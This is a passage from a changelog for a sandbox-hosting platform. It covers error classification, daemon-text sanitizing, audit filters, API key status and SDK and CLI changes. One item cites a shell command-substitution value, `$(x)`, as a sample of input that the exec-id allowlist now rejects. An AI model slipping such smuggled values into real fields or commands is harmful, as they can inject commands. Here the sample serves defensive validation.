  adds the request id to the failure text (`mention_request_id`) only when `--json` is not enabled. With
  `--json` the failure is raised unchanged, so `error.message` does not end with the suffix, and the same id is carried by a
  separate field `error.request_id`. The text line is unchanged and still ends with
  `(request id <id>)`. Replaced: the item "`str()` of the failure keeps the request id" applies to the
  text path; in `--json` mode the CLI does not write the request id into `args[0]` or `message`
  (9370a83, `cli/src/sandfort_cli/sandboxes.py`; test `tests/test_cli_r36.py`).

#### Round 35: audit filters, stricter requests, named contexts, new error codes
Each item is derived from the code and commits of round 35 (after docs commit 4b1e222). The exported
`openapi/sandfort.v1.json` is regenerated every round (936c252).
- **Image build: registry text does not reach the tenant**: the build error is no longer written to the log or
  to the exception as the daemon returned it. A failed pull of the base image (the first `FROM` in
  the Dockerfile) is classified as a pull: a refused or unreachable registry gives the same fixed
  sentence as pull, with the prefix "image build failed: " and in the same error type
  (`DriverAccessDenied`, `DriverRegistryUnreachable`). A failed build step (message "returned a
  non-zero code") gives "image build failed: a build step exited with a non-zero code", and every
  other error gives "image build failed: the Docker daemon could not complete the build". The last
  line of the build log equals the exception message; the daemon text (may name the host identity)
  goes only to the debug log. Note: these two fixed sentences do not point to the build log, the code does not do that
  (0d60831, `src/sandfort/drivers/docker/build.py`, `tests/test_image_build_errors_r35.py`).
- **Pull: "denied" at the start of a registry response is a refusal**: a response that starts with the word
  `denied` (or has a line that starts that way, e.g. ECR "denied: User: ... is not authorized") gives
  `image_access_denied`. The phrase "denied by ..." is not one (0d60831,
  `src/sandfort/drivers/docker/images.py`).
- **Pull: an unclassified error always says "could not pull <reference>"**: the message is fixed,
  without daemon text (previously it kept the cleaned message, and only text with an AWS ARN was
  replaced). The error keeps its type (timeout stays timeout, conflict stays conflict); only the
  fixed disk-full message stays as it is (0d60831, `src/sandfort/drivers/docker/images.py`).
- **Create: an invalid reference has the same form as in the pull path**: create with a reference
  the daemon cannot parse gives the same message as pull, "invalid image reference <reference>:
  invalid reference format", instead of the raw daemon message (0d60831,
  `src/sandfort/drivers/docker/containers.py`).
- **Pull: certificate errors, HTTPS mismatches and EOF are `registry_unreachable`**: texts with
  `x509:`, "certificate", "http response to https client" and `EOF` are treated as a network failure
  (the registry did not respond), so they give `registry_unreachable` (0d60831,
  `src/sandfort/drivers/docker/images.py`).
- **SDK exports `ApiKeyStatus`**: `from sandfort_sdk import ApiKeyStatus`; `DEFAULT_STATUS` in
  `api_keys.py` is typed with that `Literal`. `ApiKeyInfo.status` stays a plain `str`, so that a
  value added by a newer server is still loaded as sent (93522d7,
  `sdk/python/src/sandfort_sdk/__init__.py`, `api_keys.py`).
- **SDK: `ApiKeyInfo.status`**: `ApiKeyInfo` (and `CreatedApiKey`) carries a `status` field with
  the value the server computes at response time (`active`, `expired` or `revoked`);
  `from_payload` reads it, and a response without the field (older server) is loaded as `active`.
  `ApiKeyStatus` is a `Literal` of those three values in `sdk/python/src/sandfort_sdk/api_keys.py`.
  Limit: against an older server `status` is always `active`, so `revoked_at`
  and `expires_at` must be read there. Tests: `tests/test_sdk_api_key_status_r35.py`.
- **Audit: `request_id` and `outcome` filters, an unknown parameter is 422**: `GET /v1/audit-events`
  accepts `request_id` (exact match with the `X-Request-ID` of the request that wrote the row) and
  `outcome` (`success`, `denied` or `error`) alongside the existing `actor_id`, `action`, `target_id`, `from`, `to`,
  `order`, `cursor` and `limit`; filters are combined with AND. `GET /v1/audit-events/export` accepts
  `from`, `to`, `request_id` and `outcome`, and `GET /v1/audit-events/verify` only `from_id`. Every
  other query parameter on these three routes responds with a 422 that names it and lists the accepted ones
  (previously a typo such as `?requestid=` returned an unfiltered 200). The check runs after the check of the
  key and scope, so an unauthorized call still gets 401/403 (965782c,
  `src/sandfort/api/routes/audit.py`, `src/sandfort/db/repositories/audit.py`).
- **Request body rejects unknown fields (422)**: request body models derive from the shared base
  `RequestModel` (`extra="forbid"`), so an unknown field gives 422 `VALIDATION_ERROR` that names it,
  instead of being silently dropped. This applies to models in the schemas for sandboxes (update, resize,
  volume mounting), snapshots, image build, orgs, SSO, users, volumes, webhooks
  and toolbox (fs, git, process, PTY, sessions); key create and sandbox create already did this.
  A body that is not valid JSON gets `loc` of only `["body"]` (previously pydantic added the character
  position as a second element) (4be9773, `src/sandfort/api/schemas/common.py`,
  `src/sandfort/api/errors.py`).
- **Internal ids are not returned to a key with a label scope**: in the sandbox response `node_id` and
  `job_id` are `null` for a key with `sandbox_labels`, and in the snapshot response `source_sandbox_id` is
  `null` (the source may be a sandbox outside its scope). A key without labels sees the values as
  before (da31b5a, `src/sandfort/api/schemas/sandboxes.py`, `snapshots.py`).
- **`GET /v1/nodes`: `running_sandboxes` counts only the caller's sandboxes**: the field is the number of started
  sandboxes of the caller's org on that node, not the load of the whole host. Node rows are still
  platform-wide, the route still requires `org:read` and a key without labels, and returns only counts.
  The route is still outside the exported spec (`_IN_SCHEMA = False`) (da31b5a,
  `src/sandfort/api/routes/nodes.py`, `src/sandfort/api/schemas/nodes.py`).
- **API key has a `status` field**: the create, list and revoke responses carry `status`: `revoked` as soon as
  `revoked_at` is set, otherwise `expired` when `expires_at` is equal to or earlier than the response time,
  otherwise `active`. The server computes it on every response; `revoked` wins over `expired`
  (100d088, `src/sandfort/api/schemas/api_keys.py`). SDK `ApiKeyInfo` gets the field
  `status` in the item "SDK: `ApiKeyInfo.status`" above; CLI `key list` already computes the same status.
- **Audit re-anchor: operator and reason code, `reanchor` object in verify**: `audit-reanchor`
  accepts the options `--operator TEXT` (1 to 255 characters) and `--reason-code`
  (`incident_acknowledged`, `migration` or `other`); they are given together or not at all (otherwise an error and
  exit 1), and they are written into the details of the event `audit.chain_reanchored` as `operator` and
  `reason_code`, alongside `note`. `GET /v1/audit-events/verify` gets a `reanchor` object with the fields
  `event_id`, `operator`, `reason_code`, `acknowledged_through`, `findings`, `note` and
  `occurred_at`; it is omitted until there is a re-anchor, and `operator` and `reason_code` are `null` for
  older events without them (100d088, `src/sandfort/admin_cli.py`,
  `src/sandfort/services/audit_chain.py`, `src/sandfort/api/schemas/audit.py`).
- **Documentation pages respond to HEAD**: `/docs`, `/redoc` and `/docs/init.js` accept GET and
  HEAD; HEAD returns the status and headers of the GET response, without a body, for availability checks (52f1cd8,
  `src/sandfort/api/docs_pages.py`).
- **New `error_code` for image pull errors**: `registry_unreachable` (the network to the registry
  failed, the image may exist; retrying makes sense), `image_access_denied` (the registry
  responded and refused the pull, e.g. `unauthorized` or `denied:`; do not retry) and
  `invalid_image_reference` (the daemon cannot parse the reference, "invalid reference format"; do not
  retry). The code is chosen by the driver exception type (`DriverRegistryUnreachable`,
  `DriverAccessDenied`, `DriverInvalidReference`), never by the message text. The daemon text
  "pull access denied ... may require 'docker login'" still gives `image_not_found`. Limit:
  SDK `ErrorCode` and `is_known_error_code` do not know these three codes, so `SandboxInfo.error_code`
  carries them as a plain string (a00c406, `src/sandfort/drivers/docker/images.py`,
  `src/sandfort/services/sandbox_jobs.py`, `src/sandfort/domain/sandbox.py`).
- **SDK: typed error codes and `error_code` on the handle**: `ErrorCode` (Literal),
  the constants `ERROR_CODE_*` and `is_known_error_code(value)` are exported from `sandfort_sdk`;
  `SandboxInfo.error_code` stays `str | None`. The sandbox handle has the property `error_code`
  (the same as `sbx.info.error_code`). `ErrorCode` lists the eight earlier codes, without the three new ones from the
  previous item (f80d6aa, `sdk/python/src/sandfort_sdk/error_codes.py`, `handles.py`).
- **Named code contexts and SDK `ensure`**: `POST .../code-contexts` optionally accepts `name`
  (character rules as for sandbox names), unique among the live contexts of a sandbox. Create with
  the name of a live context returns that context with 200 instead of a new one (201); `cwd` is then not compared.
  `GET .../code-contexts?name=` returns only the context of that name (an empty list if there is none), and
  `name` is omitted from the response for an unnamed context. Named creates of the same sandbox and
  name wait for each other on a lock in that process (up to 30 s, then 409 `in_progress`). SDK:
  `code_contexts.ensure(name, language=, cwd=)` (and async), `create(..., name=, language=)` and
  `ctx.name`. State is not restored: after stop/start the same call starts a new, empty context
  of the same name (c5495cd, `src/sandfort/api/routes/toolbox/code_contexts.py`,
  `src/sandfort/toolbox/code_contexts.py`, `sdk/python/src/sandfort_sdk/code_contexts.py`).
- **More honest message when a kernel is hard-killed**: when a run of a stuck cell removes the context
  after the exec deadline, stderr instead of the driver's line about the exec deadline (cell limit plus a 5 s margin)
  carries "the cell exceeded its N s limit and the kernel did not stop when interrupted; its state
  is lost", with the limit of the cell itself (c5495cd, `src/sandfort/toolbox/code_contexts.py`).
- **A repeated create with the same `Idempotency-Key` returns the current state**: the replay returns the stored
  status code, but the current view of the sandbox, not the stored body; a sandbox deleted in the meantime
  is returned as state `destroyed`. If the row no longer exists, the stored body is returned. The key is valid
  for one day (24 h) from storage; after that it is forgotten and the request creates a new sandbox. The replay carries
  the header `Idempotent-Replayed: true`. Same commit: the `error` event in a `run_stream` stream carries
  the `x-request-id` of the stream response and its HTTP status (200), so the exception has `request_id` and
  `status_code` (`details` stays `None`) (88a424d, `src/sandfort/api/routes/sandboxes.py`,
  `sdk/python/src/sandfort_sdk/code_contexts.py`).
- **CLI: `snapshot` row, `error_code` in the error line, text for an `exec` timeout**: commands that
  print a single sandbox add a `snapshot` row (image id or reference, `-` when there is none; the table
  `sandbox list` is not changed). The error of a failed start reads "sandbox <id> is error [<error_code>]:
  ..." when the code exists. An `exec` timeout prints "error: command timed out; allow more time with
  -t/--timeout SECONDS, which goes before the sandbox reference: sandfort exec -t 60 <sandbox> --
  <command>" and first breaks the line if stderr did not end with a newline (52866ea,
  `cli/src/sandfort_cli/output.py`, `exec_cmd.py`).

#### Round 35: fixes after review
Each item is derived from the code and commits after docs commit b0d3c80. The items above stay as
written for their commits; this round changes what they describe where stated.
- **Image pull error classification compares registry responses by structure**: before comparison,
  every echo of the requested reference (and its repository paths) is removed from the daemon text, so a
  reference that contains "forbidden" (e.g. `acme/forbidden-fruit`) no longer gives a refusal. A refusal is
  recognized only by anchored phrases (`: denied:`, `denied: requested access`, `unauthorized: `,
  `status: 401`, `status: 403`, `pull access denied`, or text that ends with
  `: unauthorized`), not bare words. A network failure (dial, lookup, timeout, refused) is decided before
  a refusal, because a registry that did not respond could not have refused the pull (2e7476d,
  `src/sandfort/drivers/docker/images.py`).
- **`error_reason` for a refused or invalid image is a fixed sentence**: for `image_access_denied`
  the tenant sees "the registry refused to pull <reference>; check the image name and the registry
  access", and for `invalid_image_reference` "invalid image reference <reference>" (with
  ": invalid reference format" when the daemon said so). The daemon text, which may quote the
  host identity (e.g. the role ARN and account number in an ECR refusal), goes to the server log at debug
  level. Other errors keep their cleaned message (2e7476d,
  `src/sandfort/services/sandbox_jobs.py`, function `failure_reason`).
- **Named contexts: a transient read error does not create a duplicate name**: if the live contexts
  cannot be read (driver error), create fails instead of starting a new context. The scope
  of uniqueness is stated: it holds per API process; two creates of the same name racing between
  processes can both succeed (there is no persisted constraint). The 200 response for an existing name carries
  the `cwd` of the existing context, and the `cwd` from the request is ignored (20bd72c,
  `src/sandfort/api/routes/toolbox/code_contexts.py`).
- **The code context run body, the preview token body and the SCIM token body reject unknown fields**:
  `CodeContextRunRequest`, `MintPreviewTokenRequest` and `CreateScimTokenRequest` derive from
  `RequestModel` (`extra="forbid"`), so an unknown field gives 422 `VALIDATION_ERROR` that names it
  (20bd72c, d5631a9, `src/sandfort/api/routes/toolbox/code_contexts.py`,
  `sandbox_preview.py`, `scim_tokens.py`). Limit: the "wider search" from the message of commit d5631a9
  was not checked model by model.
- **SDK `ErrorCode` lists `registry_unreachable`, `image_access_denied` and
  `invalid_image_reference`**: `ErrorCode` and `KNOWN_ERROR_CODES` now have all eleven codes,
  the constants `ERROR_CODE_REGISTRY_UNREACHABLE`, `ERROR_CODE_IMAGE_ACCESS_DENIED` and
  `ERROR_CODE_INVALID_IMAGE_REFERENCE` exist, and `is_known_error_code()` returns `True` for these three
  codes. Retrying makes sense for `registry_unreachable` and `timeout`; for `image_access_denied` and
  `invalid_image_reference` it does not, until the reference or access changes. This corrects the limit from
  the item "New `error_code` for image pull errors" above (c980737,
  `sdk/python/src/sandfort_sdk/error_codes.py`). SDK `ApiKeyInfo` gets the field `status` in the
  item "SDK: `ApiKeyInfo.status`" above. The same commit unifies the server list `ERROR_CODES` (from the commit title; not
  checked in the code).
- **Image pull errors carry a fixed message on every path**: the pull classifier in the
  Docker driver (`classify_pull_failure`) now gives every recognized error a fixed message
  built from the reference the tenant sent, and the daemon text (may name the host identity,
  e.g. the AWS role ARN in an ECR refusal) goes only to the debug log: `DriverAccessDenied` is "the registry
  refused to pull <reference>; check the image name and the registry access",
  `DriverInvalidReference` is "invalid image reference <reference>" (with ": invalid reference
  format" when the daemon said so), and `DriverNotFound` is "no such image or snapshot:
  <reference>". Previously only `failure_reason` built the fixed message when creating a sandbox; now
  the driver itself builds it, so `failure_reason` returns the exception message. The same message arrives when creating a
  sandbox, on reset (the row's `error_reason` and the audit field `error` for `sandbox.reset_failed` are
  `failure_reason`, previously the raw driver message) and when registering a snapshot
  (`POST /v1/snapshots`, test `tests/test_snapshot_pull_denied_r35.py`). An unclassified pull
  error keeps its type and cleaned message, except when the text names the host identity (ARN):
  then it becomes a plain `DriverError` "could not pull <reference>". Limit: a reference fragment
  that contains `/`, `:` or `@` is removed from the text before comparison with the markers; a bare word
  (a reference called `denied`) stays in the text. The resize path was not separately checked in the diff
  of the commit (285d599, `src/sandfort/drivers/docker/images.py`,
  `src/sandfort/services/sandbox_jobs.py`, `src/sandfort/services/sandbox_reset.py`).
- **Containerd 401/403 texts, the bare word "denied" and "no basic auth credentials" are
  `image_access_denied`**: text that only a registry that responded can give (the word pair
  `401 Unauthorized` or `403 Forbidden`, a final `: denied` at the end of the text or line, and ECR's
  "no basic auth credentials") is classified as `DriverAccessDenied` before the check of network
  errors. The marker "failed to authorize" was added among the refusal phrases, but stays behind the transport
  check, because the same prefix is also carried by a failed token fetch (dial). The other refusal phrases
  (`: denied:`, `unauthorized: `, `status: 401`, `status: 403`) still lose to a transport error
  (285d599, `src/sandfort/drivers/docker/images.py`, tests
  `tests/test_docker_pull_classification_r35.py`).
- **SDK: the root package exports three image pull codes**: `ERROR_CODE_IMAGE_ACCESS_DENIED`,
  `ERROR_CODE_INVALID_IMAGE_REFERENCE` and `ERROR_CODE_REGISTRY_UNREACHABLE` are imported directly from
  `sandfort_sdk` and are in `__all__` (the other eight `ERROR_CODE_*` constants already were)
  (761db29, `sdk/python/src/sandfort_sdk/__init__.py`).
- **Audit 422 for an unknown query parameter does not return `input`**: each entry in `details.errors`
  carries only `type` (`extra_forbidden`), `loc` (`["query", <ime>]`) and `msg`; the value the
  caller sent is not returned (previously the entry also had `input`). The shape is the same as in
  request body validation (13274c9, `src/sandfort/api/routes/audit.py`,
  `tests/test_audit_filters_r35.py`).
- **Removed the dead constant `COUNT_PAGE_SIZE` from `src/sandfort/api/routes/nodes.py`**: the counts
  for `GET /v1/nodes` come from a single grouped query, so the constant was not used; the test
  that patched it was also removed. The route's behavior does not change. The same commit corrects the docstring of
  `sandbox_response`: `node_id` is hidden from a key with a label scope, and `job_id` is reserved and
  always `null` for every caller (13274c9, `tests/test_scoped_internals_r35.py`).
- **`job_id` is a reserved field and is always `null`**: the field description in the sandbox schema says "Reserved.
  Currently always null for every caller, org-wide and label-scoped keys alike; do not rely on
  it." The code sets `job_id=None` for every caller (c980737,
  `src/sandfort/api/schemas/sandboxes.py`). This corrects the earlier item about a key with a label scope,
  according to which a key without labels sees `job_id` "as before".
- **CLI: the `exec` timeout hint quotes the reference and respects the current `-t`**: the sandbox reference is quoted
  in the suggested command through `shlex.quote`. The suggested `-t` is twice the one that was
  in effect (60 s when `-t` is not given), at most 3600 s. When `-t` is already 3600 s or more, the message
  instead says that the command did not finish within the maximum of 3600 s and points to
  `sandfort cmd start <ref> -- <command>` (08eb485, `cli/src/sandfort_cli/exec_cmd.py`).
- **API key status follows the server clock**: `status` is computed in `key_status(key, now)` from the
  time the call takes from the application clock, the same one with which authentication compares `expires_at`,
  not from the system clock (07a4682, `src/sandfort/api/schemas/api_keys.py`).
- **Unknown query parameter in the audit routes: `VALIDATION_ERROR` with `loc` `["query", ime]`**:
  the 422 response has the code `VALIDATION_ERROR` and one `details.errors` entry per unknown parameter, with
  the fields `type` (`extra_forbidden`), `loc` (`["query", "<ime>"]`), `msg` ("Extra inputs are not
  permitted") and `input` (the passed value); the message names the parameters and lists the accepted ones
  (1be42d7, `src/sandfort/api/routes/audit.py`).
- **The `audit_events` table gets an index on `(org_id, request_id)` (migration r0019)**: the index
  `ix_audit_events_org_id_request_id` serves the `request_id` filter; without it the search scans the whole
  audit chain of the org. The migration is revision `0019` (after `0018`), `downgrade()` drops it
  (1be42d7, `src/sandfort/migrations/versions/r0019_audit_request_id_index.py`).
- **`GET /v1/nodes`: the number of running sandboxes per org from a single grouped query**:
  `running_counts(org_id)` runs a single `GROUP BY node_id` query over started sandboxes, with
  the org filter when given; the route calls it once (e376bb3,
  `src/sandfort/db/repositories/nodes.py`, `src/sandfort/api/routes/nodes.py`). The same commit, according to
  its title, shows a dash in the console for a sandbox without a node; this was not checked in the code.
- **Image build responses do not return `source_sandbox_id` to a key with a label scope**: the field
  `source_sandbox_id` in the build response is taken from `snapshot_response`, so it is `null` for a key with
  `sandbox_labels`, as on `/v1/snapshots` (72cad5d, `src/sandfort/api/schemas/image_builds.py`).

#### Round 35: fixes after the fourth review
Each item is derived from the code and the commits after docs commit daed314 (070a017 and bc871e4).
Items above remain as written for their commits; this round changes what they describe where it
is stated.
- **Image build: an error that arrives as a daemon HTTP error is classified like the one from the stream**: an error
  from the build call (daemon HTTP error or `requests` library error) goes through the same
  classification as an `error` entry from the progress stream, so it gives the same fixed sentences: rejected or
  unavailable base image registry, "image build failed: a build step exited with a non-zero
  code" or "image build failed: the Docker daemon could not complete the build". The last line
  of the build log equals the exception message on this path too (070a017,
  `src/sandfort/drivers/docker/build.py`, `tests/test_image_build_errors_r35.py`).
- **Image build: the BuildKit step sentence is recognized, and the step sentence keeps the exit code**:
  besides the classic message "returned a non-zero code", BuildKit's "did not complete
  successfully" is recognized too, so the command text (which belongs to the tenant) cannot be read as a pull error.
  When the daemon states "exit code: N", the sentence reads "image build failed: a build step exited with a
  non-zero code (exit code N)"; only the digits are carried over, no other daemon text (070a017,
  `src/sandfort/drivers/docker/build.py`). This changes the item "Image build: the registry text does not reach
  the tenant" above, where the step sentence has no suffix.
- **Pull: "context deadline exceeded" and a client timer expiry are `registry_unreachable`**:
  the texts "context deadline exceeded" and "client.timeout exceeded while awaiting headers" were added
  to the network markers, so they are treated as a network failure toward the registry (the registry did not respond), not as an
  unclassified error (070a017, `src/sandfort/drivers/docker/images.py`,
  `tests/test_docker_pull_classification_r35.py`).
- **An unclassified daemon error gives a fixed sentence, and the details go to the server log**: an error
  from the Docker daemon or the `requests` library that is not classified (not a not found, conflict, full
  disk, or pull rejection) now has the message "the sandbox runtime reported an error; the
  details are in the server log". That sentence is the `message` of the 502 `DRIVER_ERROR` response and
  the sandbox's `error_reason`, likewise. The sanitized daemon text, which may name host paths,
  sockets, and runtime internals, is logged at `WARNING` level together with the operation name and
  reference. Classified errors keep their message, and text that the
  pull classifier recognizes is passed to it unchanged (it still gives its own fixed sentences). Invariant
  in `failure_reason`: no driver error message is rewritten because each one is safe for
  the tenant (bc871e4, `src/sandfort/drivers/docker/client.py`,
  `src/sandfort/services/sandbox_jobs.py`, `tests/test_generic_driver_error_text_r35.py`).
- **The Docker driver log reader and the firecracker agent client also use fixed messages**: a failure of the
  container log stream gives "the container log stream failed; the details are in the server log", and
  the exception goes to the server log (`WARNING`). The firecracker agent client gives "the microVM agent
  reported an error; the details are in the server log (status N)" when the agent responds with a status
  outside 2xx, and "the microVM agent request failed; the details are in the server log" when the request does not
  succeed at the transport level; the agent text, or the exception, goes to the log (`WARNING`). The Firecracker driver is
  still a skeleton and is not offered (bc871e4, `src/sandfort/drivers/docker/logs.py`,
  `src/sandfort/drivers/firecracker/agent_client.py`).

#### Round 35: fixes after the fifth review
Each item is derived from the code and the commit after docs commit 24246b5 (17129e6). Items above
remain as written for their commits; this round changes what they describe where it is stated.
- **Daemon text travels outside the message (`daemon_text`), so every unclassified driver message is
  a fixed sentence on every operation**: `DriverError` got the attribute `daemon_text`. The message
  (`message`, likewise `str(exc)`) is the only text the tenant may see; `daemon_text` is
  the backend's own explanation, serves only classifiers and the server log, and never enters
  the API response. An unclassified error from the daemon or the `requests` library has the message "the sandbox
  runtime reported an error; the details are in the server log" on every driver operation, not
  only on image pull. The pull and build paths classify from that text (via
  `classification_text`: `daemon_text` when it exists, otherwise `message`) the same as before, so
  `image_not_found`, `registry_unreachable`, `image_access_denied`, and `invalid_image_reference`
  stay as they were. Previously the text that the pull classifier recognizes stayed in the error
  message; that no longer applies (17129e6, `src/sandfort/drivers/errors.py`,
  `src/sandfort/drivers/docker/client.py`, `src/sandfort/drivers/docker/images.py`,
  `tests/test_generic_driver_error_text_r35.py`).
- **Image build: an HTTP error gives the same sentences as a stream error**: an error from the build
  call itself reads `daemon_text` (otherwise the sanitized message) and goes through the same classification as an entry
  `error` from the progress stream: a 404 pull rejection gives the rejection sentence, a failed step gives
  "image build failed: a build step exited with a non-zero code" with the exit code, and the BuildKit
  sentence "did not complete successfully" gives the same step sentence. The exit code is read from
  both the classic message ("returned a non-zero code: N") and the BuildKit one ("exit code: N"); the
  last match applies, because the command text that precedes it belongs to the tenant and may contain the same
  phrase. Only the digits are carried over (17129e6, `src/sandfort/drivers/docker/build.py`).
- **The warning log names the operation, the reference, and the job ids, and truncates the daemon text**: the
  `WARNING`-level line (logger `sandfort.drivers.docker.client`) reads `docker <operation> failed
  (ref=<ref>, sandfort.org_id=<id>, sandfort.sandbox_id=<id>): <text>`. `<operation>` is the name of the
  operation as the caller specifies it (for example `container.create`, `exec.start`, `image.pull`,
  `volume.create`); the org and sandbox ids come from the job being executed and are omitted
  when the error occurs outside a job. `<text>` is the sanitized daemon text truncated to 500 characters, because
  an OCI error can repeat the command line (17129e6, `src/sandfort/drivers/docker/client.py`).
  This changes the item "An unclassified daemon error gives a fixed sentence" above, where the line carries
  only the operation and the reference.
- **The Firecracker driver no longer forwards the agent validation text**: a malformed `vm` from the agent's
  response gives the message "the sandbox agent returned a malformed vm; details are in the server log";
  the validation error text, which may quote agent internals, goes to the server log (`WARNING`)
  and to `daemon_text`. The Firecracker driver is still a skeleton and is not offered (17129e6,
  `src/sandfort/drivers/firecracker/driver.py`).
- **Cleanup during image export no longer logs false warnings**: image export checks whether the
  error is "not found" using a pure mapping (`map_driver_error`), which does not write a log, so "not found" during
  cleanup no longer leaves a `WARNING` line (17129e6,
  `src/sandfort/drivers/docker/image_export.py`).

#### Round 35: fixes after the eighth review
Each item is derived from the code and the commit after docs commit b578da8 (596ec72). Items below
remain as written for their commits; this round changes what they describe where it is stated.
- **"Not found" for a container keeps the phrase `No such container:`, and the exec-gone list accepts only
  a hexadecimal id, the replacement word, or a plain word**: a "not found" error for a container that is
  named by a short (12 or more hexadecimal characters) or full (64) daemon id keeps
  the message `No such container: the sandbox container`; the id is still replaced by the replacement word, but the sanitizer
  no longer deletes the phrase `No such container: ` before it (previously the text became "No such the
  sandbox container", did not pass the allowed-phrases list, and the tenant got "the object does
  not exist"). The exec id in the "No such exec instance" (exec-gone) allowed-phrases list accepts
  only a hexadecimal id, the replacement word "the sandbox container", or a plain word of letters, digits,
  dots, underscores, and hyphens; previously it accepted any token without spaces, `/`, and quotes.
  Text such as `No such exec instance: ab/cd` or `No such exec instance: $(x)` therefore gives the fixed
  sentence "the object does not exist", and the daemon text goes to `daemon_text` (596ec72,
  `src/sandfort/drivers/docker/client.py`, `tests/test_generic_driver_error_text_r35.py`).

#### Round 35: fixes after the seventh review
Each item is derived from the code and the commit after docs commit 53f488d (30d0dbc). Items below
remain as written for their commits; this round changes what they describe where it is stated.
- **The container reference sanitizer is case-insensitive**: the pattern that replaces the container id
  in the daemon text with the words "the sandbox container" now also matches a capital initial
  letter, so moby's text `Container <id> is not running` becomes "the sandbox
  container is not running" after sanitizing and keeps the phrase `is not running` (30d0dbc,
  `src/sandfort/drivers/docker/client.py`, `tests/test_generic_driver_error_text_r35.py`).
- **The "No such exec instance" allowed-phrases list accepts the sanitized id**: the exec id has 64
  hexadecimal characters, so sanitizing changes it to "the sandbox container". The variants `'<id>' found in
  daemon` and `: <id>` therefore accept that replacement text too (besides an id without `/`, spaces, and
  quotes), so a real id from the daemon keeps the marker "No such exec instance" instead of the fixed
  sentence (30d0dbc, `src/sandfort/drivers/docker/client.py`).
- **The exec module and the toolbox process route read the driver error's classification text**: the
  `exec` module recognizes a vanished execution (`No such exec instance`), and the toolbox process route a dead
  container (`is not running`) from the driver error's `classification_text`, not from the message the
  tenant sees. `classification_text` is the daemon text when it exists, otherwise the message; therefore the fixed
  sentences the tenant sees cannot break the recognition (30d0dbc,
  `src/sandfort/drivers/docker/exec.py`, `src/sandfort/api/routes/toolbox/process.py`,
  `tests/test_docker_exec_unit.py`).
- **`UnknownDriver` is restored from `pickle`**: the class gets `__reduce__`, which builds it from
  the constructor arguments (the driver name and the list of known drivers), because the base class
  passes the message and `ref`, which does not match the constructor signature (30d0dbc,
  `src/sandfort/drivers/registry.py`).

#### Round 35: fixes after the sixth review
Each item is derived from the code and the commit after docs commit 08fbd73 (ac1db76). Items above
remain as written for their commits; this round changes what they describe where it is stated.
- **"Not found" and "conflict" messages carry only allowed daemon phrases, otherwise a fixed sentence**:
  a "not found" or "conflict" (HTTP 409) error keeps the sanitized daemon text in the message only when
  the entire text matches one of the phrases that name the tenant's own objects (the comparison is
  case-insensitive): `No such container: <ime>`, `No such image: <referenca>`,
  `No such volume: <ime>`, `No such exec instance` (optionally with `'<id>' found in daemon` or
  `: <id>`), `<kontejner> is not running`, `container name "/<ime>" is already in use`,
  `removal of <kontejner> is already in progress`, and `<kontejner> is paused`. `<kontejner>` is
  "the sandbox container" (the container id is replaced by those words during sanitizing) or `container
  <ime>`; `is not running` also accepts a bare name. Any other text gives the fixed sentence
  "the object does not exist" (not found) or "the operation conflicts with the current
  state" (conflict), and the daemon text goes to `daemon_text`. A full-disk conflict keeps its own
  fixed sentence (ac1db76, `src/sandfort/drivers/docker/client.py`,
  `tests/test_generic_driver_error_text_r35.py`).
- **The pull-rejection sentence gives "not found" only on pull and build**: the Docker
  Hub sentence "the image could not be pulled" maps to `DriverNotFound` with its own text only for
  the `image.pull` and `image.build` operations. On every other operation the same sentence gives
  "the object does not exist", and the text goes to `daemon_text` (ac1db76,
  `src/sandfort/drivers/docker/client.py`).
- **Image build: 404 "No such image" gives "no such image or snapshot"**: an error from the build
  call itself keeps the type `DriverNotFound`. When it does not recognize a build step sentence, the message is
  "image build failed: no such image or snapshot: <reference>", and the daemon text (which may
  name host paths) does not enter the message (ac1db76, `src/sandfort/drivers/docker/build.py`,
  `tests/test_image_build_errors_r35.py`).
- **Pull and build errors are logged at `INFO` level, other operations at `WARNING`**: the
  `docker <operation> failed (...)` line from the item above has level `INFO` for `image.pull` and `image.build`
  (the tenant determines how many of them fail, and the classifiers already log the outcome), and level `WARNING` for all
  other operations. The content of the line is unchanged (ac1db76,
  `src/sandfort/drivers/docker/client.py`).
- **Driver errors do not carry daemon text when serialized**: `DriverError` defines
  `__reduce__`, which keeps only the type, the message, and `ref`; `daemon_text` is omitted, so an error
  that went through `pickle` or copying comes back without it (ac1db76,
  `src/sandfort/drivers/errors.py`).

#### Round 34: follow-up fixes and additions
Dates are commit dates (2026-11-07).
- **SDK: `run_stream` on the code context and `OutputChunk`**: `ctx.run_stream(code, timeout_s=60)`
  (sync) and `await ctx.run_stream(...)` (async) return an event stream: `OutputChunk` (`stream` is
  `"stdout"` or `"stderr"`, `data` is text) for each output event, then as the last item
  the same `CellResult` that `run` returns. Errors before the stream starts (`NotFound`, `NoContainer`,
  `ValidationFailed`) are raised by the `run_stream` call itself; a stream that ends without a result raises
  `TransportError`. The stream is closed with `close()` / `with` (async: `aclose()` / `async with`).
  `OutputChunk`, `CellStream`, and `AsyncCellStream` are exported from `sandfort_sdk`. The SDK sends
  `POST /v1/sandboxes/{id}/toolbox/code-contexts/{context_id}/run/stream` with
  `Accept: text/event-stream` and waits at most `2 * timeout_s` for a read. This commit changes only the SDK
  and its tests use a fake transport. **Correction:** the server has that route since d43eec1
  (`stream_code_context_run` in `src/sandfort/api/routes/toolbox/code_contexts.py`): it responds with
  `text/event-stream` with `stdout` and `stderr` events, then one final `result` event
  (or an `error` event if an error occurs after the stream starts), and 83dd69e records it in
  `openapi/sandfort.v1.json` (27f3931,
  `sdk/python/src/sandfort_sdk/code_contexts.py`, `_transport.py`, `__init__.py`).
- **The run's private directory is not visible in the `__main__` module's representation**: user code
  runs in the `__main__` module whose `repr` is `<module '__main__' from 'main.py'>`, so messages such as
  "Can't get attribute 'M' on <module '__main__' ...>" from `pickle` do not reveal the path
  `/tmp/.sandfort-run-<random>/`. The module's `__file__` still holds the real script path
  (b620c4d, `src/sandfort/toolbox/code_run.py`).
- **Audit routes reject a key with a label scope**: `GET /v1/audit-events`,
  `GET /v1/audit-events/export` and `GET /v1/audit-events/verify` respond with 403
  ("audit events are org-wide; use an API key without sandbox labels") when the key has
  `sandbox_labels`, even if it holds the `audit:read` scope. Reason: audit events belong to the whole
  org, and a label scope limits only sandboxes. To read the audit, use a key without
  labels. The same commit adds an `order` argument to `AuditRepository.list` in the port, with no change in
  behavior (41f9d3e, `src/sandfort/api/routes/audit.py`,
  `src/sandfort/db/repositories/ports.py`).
- **A slow or failed kernel query does not remove a healthy code context**: when a run of a stuck cell
  times out at the exec deadline, the kernel query has three outcomes. The context is removed only when the query ends with
